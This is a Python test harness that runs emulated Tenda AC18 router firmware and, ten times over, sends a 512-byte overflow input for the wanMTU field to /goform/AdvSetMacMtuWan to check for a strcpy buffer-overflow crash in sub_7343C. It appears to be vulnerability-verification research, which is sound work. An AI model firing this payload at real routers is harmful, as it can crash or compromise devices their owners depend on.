import json
import sys
from pathlib import Path

sys.path.insert(0, '/home/vboxuser/truth35-dynamic-20261219')
from mango.dynamic import dynamic_runner

rootfs = '/home/vboxuser/ac15-rootfs'
binary = '/home/vboxuser/ac15-rootfs/bin/httpd-ac18'
out = Path('/home/vboxuser/cross-fw/tenda-ac18/dyn-rulefix/sub7343C_unhooked_10_control.json')
runtime = dynamic_runner.find_runtime('arm', rootfs, binary)
print('runtime', runtime.get('label') if runtime else None, flush=True)

def run_once(rep):
    session = dynamic_runner.ServiceSession(
        runtime, port=80, host='192.168.0.1', bootstrap_path='/main.html', ready_timeout=10)
    ok = session.start()
    print('rep', rep, 'started', ok, session.error, 'cookie', bool(session.cookie), flush=True)
    if not ok:
        return {'rep': rep, 'started': False, 'error': session.error}
    def req(method, path, body, desc):
        return session.request({
            'function': 'sub_7343C', 'sink': 'strcpy', 'sink_category': 'bof',
            'param': 'wanMTU', 'value': body, 'path': path, 'method': method,
            'host': '192.168.0.1', 'port': 80,
            'headers': {'Host': '192.168.0.1:80',
                        'Content-Type': 'application/x-www-form-urlencoded',
                        'Content-Length': str(len(body.encode())),
                        'Connection': 'close'},
            'body': body, 'channel': 'form', 'desc': desc,
        }, timeout=4.0)
    rec = {'rep': rep}
    try:
        setbody = 'save=1&name0=wans.flag&value0=0'
        r1 = req('POST', '/goform/setcfm', setbody, 'set wans.flag=2 via setcfm')
        rec['setcfm'] = {'status': r1.get('status'), 'signal': r1.get('signal')}
        print('rep', rep, 'setcfm', r1.get('status'), r1.get('signal'), flush=True)
        if r1.get('status') == 'no-crash':
            body = 'wanMTU=' + 'A' * 512
            r2 = req('POST', '/goform/AdvSetMacMtuWan', body, 'sub_7343C trigger via parent endpoint')
            rec['AdvSetMacMtuWan'] = {'status': r2.get('status'), 'signal': r2.get('signal')}
            print('rep', rep, 'AdvSetMacMtuWan', r2.get('status'), r2.get('signal'), flush=True)
        else:
            rec['aborted'] = 'setcfm did not leave service alive'
    finally:
        session.stop()
    return rec

results = []
for rep in range(1, 11):
    results.append(run_once(rep))
out.write_text(json.dumps({'runtime': runtime.get('label'), 'repeats': 10, 'results': results}, ensure_ascii=False, indent=2), encoding='utf-8')
print('wrote', out)
